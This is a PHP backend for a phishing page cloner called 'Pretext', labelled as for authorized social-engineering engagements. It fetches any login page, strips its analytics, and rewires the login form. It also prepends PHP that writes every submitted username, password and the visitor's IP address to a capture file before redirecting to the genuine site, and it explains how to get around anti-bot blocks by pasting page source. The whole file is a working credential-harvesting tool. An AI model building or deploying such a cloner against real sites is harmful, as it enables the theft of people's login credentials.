<?php
/**
 * cloner.php — Page Cloner Backend (Pretext)
 * FOR AUTHORIZED PENETRATION TESTING / SOCIAL-ENGINEERING ENGAGEMENTS ONLY.
 *
 * Fetches a target login page, strips tracking/analytics, makes assets load
 * (absolute URLs or inlined base64), and rewires the login form to capture.
 *
 * Request (JSON POST):
 *   { url, fetchMethod, cleanupLevel: standard|aggressive|maximum,
 *     imageHandling: base64|external|download, fontHandling: cdn|inline|strip,
 *     outputFormat: php|html }
 * Response (JSON): { success, html, resources:{...}, warnings:[...] }  (or {success:false,error})
 *
 * SECURITY: an SSRF guard rejects private/reserved hosts before any fetch, and the
 * effective (post-redirect) host is re-validated. This tool fetches arbitrary
 * external URLs by design — run it only on an engagement host you control.
 */

header('Content-Type: application/json');
header('X-Content-Type-Options: nosniff');
error_reporting(E_ERROR | E_PARSE);
ini_set('display_errors', '0');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['success' => false, 'error' => 'Method not allowed']);
    exit;
}

$input = json_decode(file_get_contents('php://input'), true);
if (!$input || empty($input['url'])) {
    http_response_code(400);
    echo json_encode(['success' => false, 'error' => 'Missing required field: url']);
    exit;
}

$rawUrl        = (string)$input['url'];
$cl = $input['cleanupLevel']  ?? 'standard'; $cleanupLevel  = in_array($cl, ['standard','aggressive','maximum'], true) ? $cl : 'standard';
$ih = $input['imageHandling'] ?? 'external'; $imageHandling = in_array($ih, ['base64','external','download'], true) ? $ih : 'external';
$fh = $input['fontHandling']  ?? 'cdn';      $fontHandling  = in_array($fh, ['cdn','inline','strip'], true) ? $fh : 'cdn';
$of = $input['outputFormat']  ?? 'php';      $outputFormat  = in_array($of, ['php','html'], true) ? $of : 'php';
$pasteSource = isset($input['source']) ? (string)$input['source'] : '';
if (strlen($pasteSource) > 6 * 1024 * 1024) $pasteSource = substr($pasteSource, 0, 6 * 1024 * 1024);

$warnings = [];

// ── Validate URL + SSRF guard ───────────────────────────────────────────────────
if (!preg_match('#^https?://#i', $rawUrl)) $rawUrl = 'https://' . $rawUrl;
$parts = parse_url($rawUrl);
if (!$parts || empty($parts['host']) || !in_array(strtolower($parts['scheme'] ?? ''), ['http','https'], true)) {
    http_response_code(400);
    echo json_encode(['success' => false, 'error' => 'Invalid URL']);
    exit;
}
$host = $parts['host'];

function cl_host_is_public($host) {
    if (filter_var($host, FILTER_VALIDATE_IP)) {
        return (bool)filter_var($host, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE);
    }
    if (preg_match('/^(localhost|.*\.local|.*\.internal|.*\.localhost)$/i', $host)) return false;
    $ips = [];
    $a = @dns_get_record($host, DNS_A);     if ($a)   foreach ($a as $r)    if (!empty($r['ip']))   $ips[] = $r['ip'];
    $aaaa = @dns_get_record($host, DNS_AAAA); if ($aaaa) foreach ($aaaa as $r) if (!empty($r['ipv6'])) $ips[] = $r['ipv6'];
    if (!$ips) { $res = @gethostbyname($host); if ($res && $res !== $host) $ips[] = $res; }
    if (!$ips) return false;
    foreach ($ips as $ip) {
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) return false;
    }
    return true;
}

// SSRF guard only matters when we actually fetch. In paste-source mode the URL is
// just the base for resolving relative asset paths, so we don't gate on it.
if (!$pasteSource && !cl_host_is_public($host)) {
    http_response_code(400);
    echo json_encode(['success' => false, 'error' => 'Target host is not a public address (SSRF guard). Refusing to fetch private/reserved targets.']);
    exit;
}

// ── Fetch ───────────────────────────────────────────────────────────────────────
// One curl attempt at a specific HTTP version. Returns body|false; sets $err/$finalUrl/$ctype.
function cl_curl_once($url, $httpVer, $ua, $maxBytes, &$finalUrl, &$ctype, &$err) {
    $ch = curl_init($url);
    $opts = [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_MAXREDIRS      => 4,
        CURLOPT_TIMEOUT        => 20,
        CURLOPT_CONNECTTIMEOUT => 8,
        CURLOPT_USERAGENT      => $ua,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_ENCODING       => '', // accept gzip/deflate/br, curl decodes
        CURLOPT_PROTOCOLS      => defined('CURLPROTO_HTTP') ? (CURLPROTO_HTTP | CURLPROTO_HTTPS) : 0,
        CURLOPT_REDIR_PROTOCOLS=> defined('CURLPROTO_HTTP') ? (CURLPROTO_HTTP | CURLPROTO_HTTPS) : 0,
        CURLOPT_BUFFERSIZE     => 65536,
        CURLOPT_NOPROGRESS     => false,
        // Browser-like headers so anti-bot front-ends don't reset the stream.
        CURLOPT_HTTPHEADER     => [
            'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Accept-Language: en-US,en;q=0.9',
            'Sec-Fetch-Dest: document', 'Sec-Fetch-Mode: navigate',
            'Sec-Fetch-Site: none', 'Sec-Fetch-User: ?1',
            'Upgrade-Insecure-Requests: 1',
        ],
        CURLOPT_PROGRESSFUNCTION => function($ch,$dt,$dn,$ut,$un) use ($maxBytes){ return ($dn > $maxBytes) ? 1 : 0; },
    ];
    if ($httpVer !== null && defined('CURLOPT_HTTP_VERSION')) $opts[CURLOPT_HTTP_VERSION] = $httpVer;
    curl_setopt_array($ch, $opts);
    $body = curl_exec($ch);
    if ($body === false) { $err = curl_error($ch); curl_close($ch); return false; }
    $finalUrl = curl_getinfo($ch, CURLINFO_EFFECTIVE_URL) ?: $url;
    $ctype    = curl_getinfo($ch, CURLINFO_CONTENT_TYPE) ?: '';
    curl_close($ch);
    return substr($body, 0, $maxBytes);
}

function cl_fetch($url, &$finalUrl, &$ctype, &$err) {
    $ua = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36';
    $maxBytes = 3 * 1024 * 1024; // 3MB cap
    if (function_exists('curl_init')) {
        // Attempt 1: HTTP/2 (TLS). Many sites prefer it.
        $v2 = defined('CURL_HTTP_VERSION_2TLS') ? CURL_HTTP_VERSION_2TLS : (defined('CURL_HTTP_VERSION_2_0') ? CURL_HTTP_VERSION_2_0 : null);
        $e1 = '';
        $body = cl_curl_once($url, $v2, $ua, $maxBytes, $finalUrl, $ctype, $e1);
        if ($body !== false) return $body;
        // Attempt 2: fall back to HTTP/1.1 — fixes "HTTP/2 stream N reset (PROTOCOL_ERROR)"
        // and other h2 negotiation resets that strict/anti-bot front-ends trigger.
        $v11 = defined('CURL_HTTP_VERSION_1_1') ? CURL_HTTP_VERSION_1_1 : null;
        $e2 = '';
        $body = cl_curl_once($url, $v11, $ua, $maxBytes, $finalUrl, $ctype, $e2);
        if ($body !== false) return $body;
        $err = 'Fetch failed: ' . $e1 . ($e2 && $e2 !== $e1 ? ' (HTTP/1.1 retry also failed: ' . $e2 . ')' : '');
        return false;
    }
    // Fallback: shell curl
    $tmp = tempnam(sys_get_temp_dir(), 'cl_');
    $cmd = 'curl -s -L -k --max-redirs 4 --max-time 15 --max-filesize ' . $maxBytes
         . ' --proto =http,https --proto-redir =http,https'
         . ' -A ' . escapeshellarg($ua)
         . ' -o ' . escapeshellarg($tmp)
         . ' -w ' . escapeshellarg('%{url_effective}|%{content_type}')
         . ' ' . escapeshellarg($url);
    $meta = shell_exec($cmd);
    $body = file_exists($tmp) ? file_get_contents($tmp) : false;
    @unlink($tmp);
    if ($body === false || $body === '') { $err = 'Fetch failed (shell curl).'; return false; }
    $m = explode('|', (string)$meta);
    $finalUrl = $m[0] ?: $url;
    $ctype    = $m[1] ?? '';
    return substr($body, 0, $maxBytes);
}

$finalUrl = $url = $rawUrl;
$ctype = ''; $err = '';
if ($pasteSource !== '') {
    // Paste-source mode: process the HTML the user supplied (View Source → paste).
    // No network fetch, so anti-bot / HTTP-2 resets can't block it. The URL is used
    // only as the base for making relative asset paths absolute.
    $html = $pasteSource;
    $finalUrl = $rawUrl;
    $warnings[] = 'Processed from pasted page source (no fetch). Relative assets resolved against ' . $host . '.';
} else {
    $html = cl_fetch($rawUrl, $finalUrl, $ctype, $err);
    if ($html === false) {
        http_response_code(502);
        echo json_encode([
            'success' => false,
            'error'   => $err ?: 'Could not fetch URL',
            'canPasteSource' => true,
            'hint'    => 'The target blocked the fetch (common with Cloudflare / anti-bot sites). Open the page in your browser, use View Source, and paste the HTML into "Paste source" to clone it without fetching.',
        ]);
        exit;
    }
    // Re-validate the effective host after any redirects.
    $fp = parse_url($finalUrl);
    if (!empty($fp['host']) && !cl_host_is_public($fp['host'])) {
        http_response_code(400);
        echo json_encode(['success' => false, 'error' => 'Redirected to a non-public host (SSRF guard).']);
        exit;
    }
}
$baseUrl = $finalUrl;

// ── Parse + clean with DOMDocument ──────────────────────────────────────────────
$trackerNeedles = [
    'google-analytics.com','googletagmanager.com','googleadservices.com','gtag(',
    'connect.facebook.net','facebook.com/tr','fbq(','hotjar.com','static.hotjar',
    'intercom.io','intercomcdn','cdn.segment.com','segment.io','clarity.ms',
    'doubleclick.net','adnxs.com','amazon-adsystem.com','bat.bing.com','_satellite',
    'snap.licdn.com','static.ads-twitter.com','cdn.mxpnl.com','mixpanel','fullstory.com',
    'pendo.io','optimizely','sentry.io','datadoghq','newrelic','nr-data.net','_paq'
];
$resources = ['imagesInlined'=>0,'scriptsRemoved'=>0,'trackersStripped'=>0,'externalUrlsRemaining'=>0,'externalUrls'=>[]];

libxml_use_internal_errors(true);
$dom = new DOMDocument('1.0', 'UTF-8');
$loaded = $dom->loadHTML('<?xml encoding="UTF-8">' . $html, LIBXML_NOWARNING | LIBXML_NOERROR | LIBXML_NONET);
libxml_clear_errors();
if (!$loaded) {
    http_response_code(422);
    echo json_encode(['success' => false, 'error' => 'Fetched content could not be parsed as HTML']);
    exit;
}
$xp = new DOMXPath($dom);

function cl_abs($rel, $base) {
    if ($rel === '' || $rel === null) return $rel;
    if (preg_match('#^(https?:)?//#i', $rel)) return (strpos($rel, '//') === 0 ? 'https:' . $rel : $rel);
    if (preg_match('~^(data:|mailto:|tel:|javascript:|#)~i', $rel)) return $rel;
    $b = parse_url($base);
    if (!$b || empty($b['host'])) return $rel;
    $scheme = $b['scheme'] ?? 'https'; $host = $b['host'];
    $port = isset($b['port']) ? ':' . $b['port'] : '';
    if (strpos($rel, '/') === 0) return "$scheme://$host$port$rel";
    $path = isset($b['path']) ? preg_replace('#/[^/]*$#', '/', $b['path']) : '/';
    if ($path === '') $path = '/';
    return "$scheme://$host$port$path$rel";
}

// Remove <base> (so our absolute rewrites win) and record it
foreach (iterator_to_array($dom->getElementsByTagName('base')) as $b) { $b->parentNode->removeChild($b); }

// 1) Scripts: strip trackers (all levels); strip more at higher levels
foreach (iterator_to_array($dom->getElementsByTagName('script')) as $s) {
    $src = $s->getAttribute('src');
    $txt = $s->textContent;
    $isTracker = false;
    foreach ($trackerNeedles as $n) {
        if (($src && stripos($src, $n) !== false) || ($txt && stripos($txt, $n) !== false)) { $isTracker = true; break; }
    }
    if ($isTracker) { $s->parentNode->removeChild($s); $resources['trackersStripped']++; $resources['scriptsRemoved']++; continue; }
    if ($cleanupLevel === 'aggressive' || $cleanupLevel === 'maximum') {
        $s->parentNode->removeChild($s); $resources['scriptsRemoved']++;
    }
}

// 2) aggressive/maximum extras
if ($cleanupLevel === 'aggressive' || $cleanupLevel === 'maximum') {
    foreach (iterator_to_array($dom->getElementsByTagName('noscript')) as $ns) { $ns->parentNode->removeChild($ns); }
    // strip comments
    foreach (iterator_to_array($xp->query('//comment()')) as $c) { $c->parentNode->removeChild($c); }
}
if ($cleanupLevel === 'maximum') {
    foreach (iterator_to_array($xp->query('//@*')) as $attr) {
        if (stripos($attr->nodeName, 'on') === 0) { $attr->ownerElement->removeAttribute($attr->nodeName); }
    }
}

// 3) Fonts
if ($fontHandling === 'strip') {
    foreach (iterator_to_array($dom->getElementsByTagName('link')) as $l) {
        $href = $l->getAttribute('href');
        if (stripos($href, 'fonts.googleapis.com') !== false || stripos($href, 'fonts.gstatic.com') !== false
            || stripos($href, 'use.typekit') !== false || stripos($l->getAttribute('rel'), 'font') !== false) {
            $l->parentNode->removeChild($l);
        }
    }
} elseif ($fontHandling === 'inline') {
    $warnings[] = 'Font inlining is not performed server-side; font CDN links were left as-is.';
    $fontHandling = 'cdn';
}

// 4) Make stylesheet/link + image URLs absolute (so they load), or inline images
foreach (iterator_to_array($dom->getElementsByTagName('link')) as $l) {
    if ($l->getAttribute('href')) $l->setAttribute('href', cl_abs($l->getAttribute('href'), $baseUrl));
}
foreach (['img','source'] as $tag) {
    foreach (iterator_to_array($dom->getElementsByTagName($tag)) as $el) {
        foreach (['src','srcset','href'] as $a) {
            if (!$el->hasAttribute($a)) continue;
            if ($a === 'srcset') {
                $parts2 = array_map('trim', explode(',', $el->getAttribute('srcset')));
                $el->setAttribute('srcset', implode(', ', array_map(function($p) use ($baseUrl){
                    $seg = preg_split('/\s+/', $p, 2);
                    return cl_abs($seg[0], $baseUrl) . (isset($seg[1]) ? ' ' . $seg[1] : '');
                }, $parts2)));
            } else {
                $el->setAttribute($a, cl_abs($el->getAttribute($a), $baseUrl));
            }
        }
    }
}

// Optional base64 inlining of <img src> (capped)
if ($imageHandling === 'base64') {
    $budget = 2 * 1024 * 1024; $used = 0; $count = 0;
    foreach (iterator_to_array($dom->getElementsByTagName('img')) as $img) {
        if ($count >= 25 || $used >= $budget) break;
        $src = $img->getAttribute('src');
        if (!$src || stripos($src, 'data:') === 0) continue;
        $ih = parse_url($src, PHP_URL_HOST);
        if (!$ih || !cl_host_is_public($ih)) continue;
        $f=''; $c=''; $e='';
        $bin = cl_fetch($src, $f, $c, $e);
        if ($bin === false || strlen($bin) > 512*1024) continue;
        $mime = $c ?: 'image/png';
        if (strpos($mime, ';') !== false) $mime = trim(explode(';', $mime)[0]);
        if (stripos($mime, 'image/') !== 0) continue;
        $img->setAttribute('src', 'data:' . $mime . ';base64,' . base64_encode($bin));
        $used += strlen($bin); $count++; $resources['imagesInlined']++;
    }
} elseif ($imageHandling === 'download') {
    $warnings[] = 'Image download-to-disk is disabled; images were left as absolute external URLs.';
}

// Convert inline style url(...) and <a href>/form action handled below; count remaining externals
foreach (iterator_to_array($xp->query('//@src | //@href')) as $attr) {
    $v = $attr->nodeValue;
    if (preg_match('#^https?://#i', $v)) {
        $resources['externalUrls'][] = $v;
    }
}
$resources['externalUrls'] = array_values(array_unique($resources['externalUrls']));
$resources['externalUrlsRemaining'] = count($resources['externalUrls']);
if ($resources['externalUrlsRemaining'] > 40) $resources['externalUrls'] = array_slice($resources['externalUrls'], 0, 40);

// 5) Rewire the login form to capture ───────────────────────────────────────────
$pw = $xp->query('//input[translate(@type,"PASSWORD","password")="password"]');
$form = null;
if ($pw->length) {
    $node = $pw->item(0);
    while ($node && $node->nodeName !== 'form') $node = $node->parentNode;
    $form = $node;
    $pw->item(0)->setAttribute('name', 'password');
}
if (!$form) {
    $forms = $dom->getElementsByTagName('form');
    if ($forms->length) $form = $forms->item(0);
}
$captureNote = '';
if ($form) {
    // Identify a username/email field and rename to 'login'
    $userField = null;
    foreach (['input[translate(@type,"EMAIL","email")="email"]','input[@type="tel"]','input[translate(@type,"TEXT","text")="text"]','input[not(@type)]'] as $q) {
        $r = $xp->query('.//' . $q, $form);
        if ($r->length) { $userField = $r->item(0); break; }
    }
    if ($userField && strtolower($userField->getAttribute('name')) !== 'password') $userField->setAttribute('name', 'login');

    $form->setAttribute('method', 'post');
    if ($outputFormat === 'html') {
        $form->setAttribute('action', 'capture.php');
        $hidden = $dom->createElement('input');
        $hidden->setAttribute('type', 'hidden');
        $hidden->setAttribute('name', '_redirect');
        $hidden->setAttribute('value', $baseUrl);
        $form->appendChild($hidden);
    } else {
        $form->setAttribute('action', ''); // self (PHP capture block prepended below)
    }
} else {
    $warnings[] = 'No form was found on the page — add a capture form manually.';
}

// 6) Serialize
$dom->encoding = 'UTF-8';
$out = $dom->saveHTML();
// strip the xml-encoding shim we injected
$out = preg_replace('/^<\?xml encoding="UTF-8"\?>\s*/', '', $out);
$out = str_replace('<?xml encoding="UTF-8">', '', $out);

if ($outputFormat === 'php') {
    $redir = addslashes($baseUrl);
    $phpHead = "<?php\n"
        . "// Pretext cloned capture page — authorized engagements only.\n"
        . "if (\$_SERVER['REQUEST_METHOD'] === 'POST') {\n"
        . "    \$dataDir = getenv('PRETEXT_DATA_DIR') ?: __DIR__;\n"
        . "    \$fields = array();\n"
        . "    foreach (\$_POST as \$k => \$v) { if (\$k === '_redirect') continue; \$fields[] = \$k . '=' . (is_array(\$v) ? json_encode(\$v) : \$v); }\n"
        . "    \$line = '[' . date('c') . '] ' . (isset(\$_SERVER['REMOTE_ADDR']) ? \$_SERVER['REMOTE_ADDR'] : '') . ' | ' . implode(' | ', \$fields) . \"\\n\";\n"
        . "    @file_put_contents(\$dataDir . '/captured_clone.txt', \$line, FILE_APPEND | LOCK_EX);\n"
        . "    header('Location: " . $redir . "');\n"
        . "    exit;\n"
        . "}\n"
        . "?>\n";
    $out = $phpHead . $out;
}

echo json_encode([
    'success'   => true,
    'html'      => $out,
    'resources' => $resources,
    'warnings'  => $warnings,
], JSON_UNESCAPED_SLASHES);
